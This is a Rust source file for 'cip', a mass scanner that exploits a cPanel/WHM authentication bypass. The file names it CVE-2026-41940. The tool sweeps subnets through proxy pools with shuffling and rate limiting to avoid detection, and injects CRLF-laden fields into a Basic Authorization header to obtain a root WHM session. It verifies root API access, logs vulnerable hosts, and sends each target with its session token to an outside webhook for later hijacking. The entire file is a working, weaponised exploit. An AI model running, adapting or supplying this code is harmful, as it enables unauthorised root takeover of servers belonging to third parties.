//! cip - CVE-2026-41940 cPanel/WHM auth bypass subnet scanner.
//! Usage: cip ips.txt [--webhook URL] [--proxy-file proxies.txt]

use std::fs::OpenOptions;
use std::io::Write;
use std::net::ToSocketAddrs;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use base64::Engine;
use reqwest::header::{AUTHORIZATION, COOKIE, HOST, LOCATION, SET_COOKIE};
use reqwest::{redirect::Policy, Client};
use tokio::sync::{Mutex, Semaphore};
use tokio_socks::tcp::Socks5Stream;

const CVE: &str = "CVE-2026-41940";

fn col(code: &str) -> String {
    if std::io::IsTerminal::is_terminal(&std::io::stdout()) {
        format!("\x1b[{}m", code)
    } else {
        String::new()
    }
}

fn out(tag: &str, code: &str, a: &str, b: &str) {
    println!("{}{}\x1b[0m {:<22} \x1b[90m{}\x1b[0m", col(code), tag, a, b);
}

fn scheme(port: u16) -> &'static str {
    match port {
        2086 | 2082 => "http",
        _ => "https",
    }
}

fn payload() -> String {
    let raw = b"root:x\r\nsuccessful_internal_auth_with_timestamp=9999999999\r\nuser=root\r\ntfa_verified=1\r\nhasroot=1";
    base64::engine::general_purpose::STANDARD.encode(raw)
}

// ------------------------------------------------------------------ rng
struct Rng(u64);

impl Rng {
    fn new() -> Self {
        let n = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.subsec_nanos() as u64)
            .unwrap_or(1);
        Rng((n ^ ((std::process::id() as u64) << 32)) | 1)
    }
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }
    fn pick(&mut self, n: usize) -> usize {
        if n == 0 { 0 } else { (self.next() % n as u64) as usize }
    }
}

// ------------------------------------------------------------------ proxies
struct Pool {
    socks: Vec<String>,
    http: Vec<String>,
}

impl Pool {
    fn load(path: &str) -> Self {
        let mut socks = Vec::new();
        let mut http = Vec::new();
        if !path.is_empty() {
            if let Ok(t) = std::fs::read_to_string(path) {
                for l in t.lines() {
                    let l = l.trim();
                    if l.is_empty() || l.starts_with('#') {
                        continue;
                    }
                    if l.starts_with("socks") {
                        socks.push(
                            l.trim_start_matches("socks5h://")
                                .trim_start_matches("socks5://")
                                .trim_start_matches("socks4://")
                                .to_string(),
                        );
                    } else {
                        http.push(if l.contains("://") { l.to_string() } else { format!("http://{l}") });
                    }
                }
            }
            out("[*]", "96", "proxies", &format!("{} socks / {} http", socks.len(), http.len()));
        }
        Pool { socks, http }
    }
}

struct Rate {
    next: Mutex<Instant>,
    gap: Duration,
}

impl Rate {
    fn new(rps: f64) -> Self {
        let gap = if rps > 0.0 { Duration::from_secs_f64(1.0 / rps) } else { Duration::ZERO };
        Rate { next: Mutex::new(Instant::now()), gap }
    }
    async fn wait(&self) {
        if self.gap.is_zero() {
            return;
        }
        let mut n = self.next.lock().await;
        let now = Instant::now();
        if *n > now {
            tokio::time::sleep(*n - now).await;
        }
        *n = Instant::now() + self.gap;
    }
}

fn shuffle(v: &mut [String]) {
    let mut r = Rng::new();
    for i in (1..v.len()).rev() {
        v.swap(i, r.pick(i + 1));
    }
}

// ------------------------------------------------------------------ targets
fn expand(path: &str, cap: usize) -> (usize, Vec<String>) {
    let mut nets = 0usize;
    let mut addrs = Vec::new();
    let text = match std::fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("cannot read {path}: {e}");
            std::process::exit(1);
        }
    };
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Ok(net) = line.parse::<ipnet::Ipv4Net>() {
            nets += 1;
            if net.prefix_len() >= 31 {
                addrs.push(net.network().to_string());
                continue;
            }
            for (i, ip) in net.hosts().enumerate() {
                if cap > 0 && i >= cap {
                    out("[!]", "93", "capped", &format!("{line} @ {cap}"));
                    break;
                }
                addrs.push(ip.to_string());
            }
            continue;
        }
        match format!("{line}:0").to_socket_addrs().ok().and_then(|mut i| i.next()) {
            Some(a) => {
                nets += 1;
                addrs.push(a.ip().to_string());
            }
            None => out("[!]", "91", "bad target", line),
        }
    }
    (nets, addrs)
}

// ------------------------------------------------------------------ chain
#[derive(PartialEq)]
enum Verdict {
    Vuln,
    NotCpanel,
    Dead,
    NoCookie,
    NoInject,
    Fail,
}

async fn check(c: &Client, ip: &str, port: u16, stage: u64) -> (Verdict, String, String) {
    let base = format!("{}://{}:{}", scheme(port), ip, port);
    let sd = Duration::from_millis(stage);
    macro_rules! gap {
        () => {
            if !sd.is_zero() {
                tokio::time::sleep(sd).await;
            }
        };
    }

    // stage 0 - canonical hostname
    let r0 = match c.get(format!("{base}/openid_connect/cpanelid")).send().await {
        Ok(r) => r,
        Err(_) => return (Verdict::Dead, String::new(), String::new()),
    };
    let host = if r0.status().is_redirection() {
        r0.headers()
            .get(LOCATION)
            .and_then(|v| v.to_str().ok())
            .and_then(|l| l.split('/').nth(2))
            .map(str::to_string)
    } else {
        None
    };
    if host.is_none() && !r0.status().is_redirection() {
        let srv = r0.headers().get("server").and_then(|v| v.to_str().ok()).unwrap_or("").to_lowercase();
        if !srv.contains("cpsrvd") {
            let body = r0.text().await.unwrap_or_default().to_lowercase();
            if !["whm", "cpanel", "webhost manager"].iter().any(|k| body.contains(k)) {
                return (Verdict::NotCpanel, String::new(), String::new());
            }
        }
    }
    gap!();

    // stage 1 - preauth session
    let mut req = c.post(format!("{base}/login/?login_only=1")).form(&[("user", "root"), ("pass", "x")]);
    if let Some(h) = &host {
        req = req.header(HOST, h);
    }
    let r1 = match req.send().await {
        Ok(r) => r,
        Err(_) => return (Verdict::Dead, String::new(), String::new()),
    };
    let mut sess = String::new();
    for v in r1.headers().get_all(SET_COOKIE) {
        if let Ok(s) = v.to_str() {
            if let Some(p) = s.split("whostmgrsession=").nth(1) {
                sess = p.split(';').next().unwrap_or("").to_string();
                break;
            }
        }
    }
    if sess.is_empty() {
        return (Verdict::NoCookie, String::new(), String::new());
    }
    let sess = sess.replace("%3a", ":").replace("%3A", ":");
    let sess = sess.split("%2C").next().unwrap_or("").trim_start_matches(':').to_string();
    gap!();

    // stage 2 - CRLF injection
    let mut req = c
        .get(format!("{base}/"))
        .header(COOKIE, format!("whostmgrsession={sess}"))
        .header(AUTHORIZATION, format!("Basic {}", payload()));
    if let Some(h) = &host {
        req = req.header(HOST, h);
    }
    let r2 = match req.send().await {
        Ok(r) => r,
        Err(_) => return (Verdict::Dead, String::new(), String::new()),
    };
    let loc = r2.headers().get(LOCATION).and_then(|v| v.to_str().ok()).unwrap_or("").to_string();
    let token = match loc.split("/cpsess").nth(1) {
        Some(t) => format!("/cpsess{}", t.split('/').next().unwrap_or("")),
        None => return (Verdict::NoInject, String::new(), String::new()),
    };
    gap!();

    // stage 3 - do_token_denied gadget
    let mut req = c
        .get(format!("{base}/scripts2/listaccts"))
        .header(COOKIE, format!("whostmgrsession={sess}"));
    if let Some(h) = &host {
        req = req.header(HOST, h);
    }
    let _ = req.send().await;
    gap!();

    // stage 4 - verify root
    let mut req = c
        .get(format!("{base}{token}/json-api/version"))
        .header(COOKIE, format!("whostmgrsession={sess}"));
    if let Some(h) = &host {
        req = req.header(HOST, h);
    }
    if let Ok(r) = req.send().await {
        if r.status().as_u16() == 200 {
            let body = r.text().await.unwrap_or_default();
            if let Ok(j) = serde_json::from_str::<serde_json::Value>(&body) {
                if j.get("result").and_then(|v| v.as_i64()) == Some(1) || j.get("version").is_some() {
                    let v = j.get("version").and_then(|v| v.as_str()).unwrap_or("?").to_string();
                    return (Verdict::Vuln, v, token);
                }
            } else if body.contains("version") {
                return (Verdict::Vuln, "?".into(), token);
            }
        }
    }
    (Verdict::Fail, String::new(), String::new())
}

fn banner() {
    println!(
        "{}   ___ _ ____\n  / __(_)  _ \\\n | |  _| |_) |   {}CVE{} {}\n | | | |  __/    cPanel & WHM auth bypass\n |_| |_|_|       CRLF injection · root WHM · routed{}\n",
        col("96"), col("97"), "2026-41940", col("96"), col("0")
    );
}

async fn webhook_task(url: String, mut rx: tokio::sync::mpsc::Receiver<(String, u16, String, String)>) {
    let c = Client::builder().danger_accept_invalid_certs(true).build().unwrap();
    while let Some((ip, port, ver, token)) = rx.recv().await {
        let target = format!("{}://{}:{}", scheme(port), ip, port);
        let body = serde_json::json!({"embeds":[{
            "title": format!("cPanel WHM ROOT — {ip}:{port}"),
            "color": 0x00FF88,
            "description": format!("**{CVE}** confirmed — unauthenticated root WHM access"),
            "fields": [
                {"name":"Target","value":format!("`{target}`"),"inline":false},
                {"name":"Version","value":ver,"inline":true},
                {"name":"Token","value":format!("`{token}`"),"inline":true},
                {"name":"API","value":format!("`{target}{token}/json-api/version`"),"inline":false}
            ],
            "footer":{"text":"cip.rs · hijack with cPanelSniper"}
        }]});
        for n in 0..3u32 {
            match c.post(&url).json(&body).send().await {
                Ok(r) if r.status().is_success() => break,
                _ => tokio::time::sleep(Duration::from_secs(1 + n as u64)).await,
            }
        }
        tokio::time::sleep(Duration::from_millis(350)).await;
    }
}

// ------------------------------------------------------------------ main
#[tokio::main]
async fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 2 {
        eprintln!("usage: cip ips.txt [--webhook URL] [--proxy-file f] [--ports 2087,2086] [--cap 1024] [--rate 40] [--stage-delay 400] [--conc 1500] [--threads 60] [--no-randomize]");
        std::process::exit(2);
    }

    let mut file: Option<String> = None;
    let mut webhook = String::new();
    let mut proxy_file = String::new();
    let mut ports = vec![2087u16, 2086];
    let mut cap = 1024usize;
    let mut conc = 1500usize;
    let mut threads = 60usize;
    let mut rate = 0.0f64;
    let mut stage = 0u64;
    let mut randomize = true;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "--webhook" if i + 1 < args.len() => { webhook = args[i + 1].clone(); i += 2; }
            "--proxy-file" if i + 1 < args.len() => { proxy_file = args[i + 1].clone(); i += 2; }
            "--ports" if i + 1 < args.len() => {
                ports = args[i + 1].split(',').filter_map(|p| p.trim().parse().ok()).collect();
                i += 2;
            }
            "--cap" if i + 1 < args.len() => { cap = args[i + 1].parse().unwrap_or(1024); i += 2; }
            "--conc" if i + 1 < args.len() => { conc = args[i + 1].parse().unwrap_or(1500); i += 2; }
            "--threads" if i + 1 < args.len() => { threads = args[i + 1].parse().unwrap_or(60); i += 2; }
            "--rate" if i + 1 < args.len() => { rate = args[i + 1].parse().unwrap_or(0.0); i += 2; }
            "--stage-delay" if i + 1 < args.len() => { stage = args[i + 1].parse().unwrap_or(0); i += 2; }
            "--no-randomize" => { randomize = false; i += 1; }
            a if !a.starts_with("--") => { file = Some(a.to_string()); i += 1; }
            _ => i += 1,
        }
    }
    let file = file.expect("no target file");

    let pool = Arc::new(Pool::load(&proxy_file));

    let mk = || {
        Client::builder()
            .danger_accept_invalid_certs(true)
            .redirect(Policy::none())
            .timeout(Duration::from_secs(12))
            .user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0")
    };
    let mut clients = vec![mk().build().unwrap()];
    for p in &pool.http {
        if let Ok(proxy) = reqwest::Proxy::all(p) {
            if let Ok(c) = mk().proxy(proxy).build() {
                clients.push(c);
            }
        }
    }
    let clients = Arc::new(clients);
    out("[*]", "96", "clients", &format!("{} egress paths", clients.len()));

    let (tx, rx) = tokio::sync::mpsc::channel(256);
    if !webhook.is_empty() {
        match clients[0].post(&webhook).json(&serde_json::json!({"content":"cip.rs online"})).send().await {
            Ok(r) if r.status().is_success() => out("[*]", "92", "webhook", "verified"),
            _ => out("[!]", "91", "webhook", "unreachable"),
        }
        tokio::spawn(webhook_task(webhook.clone(), rx));
    } else {
        drop(rx);
    }

    banner();
    let (nets, mut addrs) = expand(&file, cap);
    if randomize {
        shuffle(&mut addrs);
        out("[*]", "96", "order", "shuffled");
    }
    out("[*]", "96", "targets", &format!("{nets} nets / {} addrs", addrs.len()));
    out("[*]", "96", "ports", &format!("{ports:?}"));

    let started = Instant::now();
    let sem = Arc::new(Semaphore::new(conc));
    let limiter = Arc::new(Rate::new(rate));
    let found = Arc::new(Mutex::new(Vec::<(String, u16)>::new()));
    let mut set = tokio::task::JoinSet::new();
    let mut seed = Rng::new();

    for ip in addrs.clone() {
        for &p in &ports {
            let (ip2, sem2, found2, lim, pool2) =
                (ip.clone(), sem.clone(), found.clone(), limiter.clone(), pool.clone());
            let socks = if pool2.socks.is_empty() {
                None
            } else {
                Some(pool2.socks[seed.pick(pool2.socks.len())].clone())
            };
            set.spawn(async move {
                let _p = sem2.acquire().await.unwrap();
                lim.wait().await;
                let ok = match socks {
                    Some(px) => tokio::time::timeout(
                        Duration::from_secs(8),
                        Socks5Stream::connect(px.as_str(), (ip2.as_str(), p)),
                    )
                    .await
                    .map(|r| r.is_ok())
                    .unwrap_or(false),
                    None => tokio::time::timeout(
                        Duration::from_secs(3),
                        tokio::net::TcpStream::connect((ip2.as_str(), p)),
                    )
                    .await
                    .map(|r| r.is_ok())
                    .unwrap_or(false),
                };
                if ok {
                    found2.lock().await.push((ip2, p));
                }
            });
        }
    }
    while set.join_next().await.is_some() {}
    let hits = found.lock().await.clone();
    let hit_count = hits.len();
    out("[*]", "96", "open", &format!("{hit_count}"));

    let stop = Arc::new(AtomicBool::new(false));
    {
        let s = stop.clone();
        tokio::spawn(async move {
            let _ = tokio::signal::ctrl_c().await;
            s.store(true, Ordering::SeqCst);
        });
    }

    let vuln = Arc::new(AtomicUsize::new(0));
    let csem = Arc::new(Semaphore::new(threads));
    let mut chain = tokio::task::JoinSet::new();

    for (ip, port) in hits {
        let (csem2, vuln2, tx2, stop2, cls) =
            (csem.clone(), vuln.clone(), tx.clone(), stop.clone(), clients.clone());
        let c = cls[seed.pick(cls.len())].clone();
        chain.spawn(async move {
            if stop2.load(Ordering::SeqCst) {
                return;
            }
            let _p = csem2.acquire().await.unwrap();
            let (v, ver, token) = check(&c, &ip, port, stage).await;
            let target = format!("{}://{}:{}", scheme(port), ip, port);
            match v {
                Verdict::Vuln => {
                    vuln2.fetch_add(1, Ordering::SeqCst);
                    out("[+]", "92", &format!("{ip}:{port}"), &format!("ROOT {ver} {token}"));
                    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open("vuln.txt") {
                        let _ = writeln!(f, "{target}");
                    }
                    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open("vuln_ips.txt") {
                        let _ = writeln!(f, "{ip}");
                    }
                    if !webhook.is_empty() {
                        let _ = tx2.send((ip, port, ver, token)).await;
                    }
                }
                Verdict::NotCpanel => out("[-]", "90", &format!("{ip}:{port}"), "not cpanel"),
                Verdict::Fail | Verdict::NoInject | Verdict::NoCookie => {
                    out("[-]", "93", &format!("{ip}:{port}"), "chain failed")
                }
                Verdict::Dead => {}
            }
        });
    }
    while chain.join_next().await.is_some() {}

    let el = started.elapsed().as_secs();
    let n = vuln.load(Ordering::SeqCst);
    let bar = "=".repeat(60);
    println!("\n{}{}{}", col("92"), bar, col("0"));
    println!("  {n} vulnerable · {hit_count} open · {} addrs · {el}s", addrs.len());
    if n > 0 {
        println!("  targets -> vuln.txt");
    }
    println!("{}{}{}", col("92"), bar, col("0"));
}
